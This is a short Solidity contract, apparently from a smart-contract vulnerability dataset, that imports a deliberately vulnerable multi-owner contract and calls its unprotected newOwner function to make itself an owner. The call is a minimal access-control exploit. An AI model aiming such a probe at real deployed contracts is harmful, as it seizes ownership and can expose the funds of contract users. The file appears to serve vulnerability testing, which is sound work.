pragma solidity ^0.4.24;
import "../dataset/access_control/multiowned_vulnerable.sol";

contract MultiOwnedAccessProbe {
    function attemptRegistration(TestContract target) external returns (bool) {
        return target.newOwner(address(this));
    }

    function() external payable {}
}
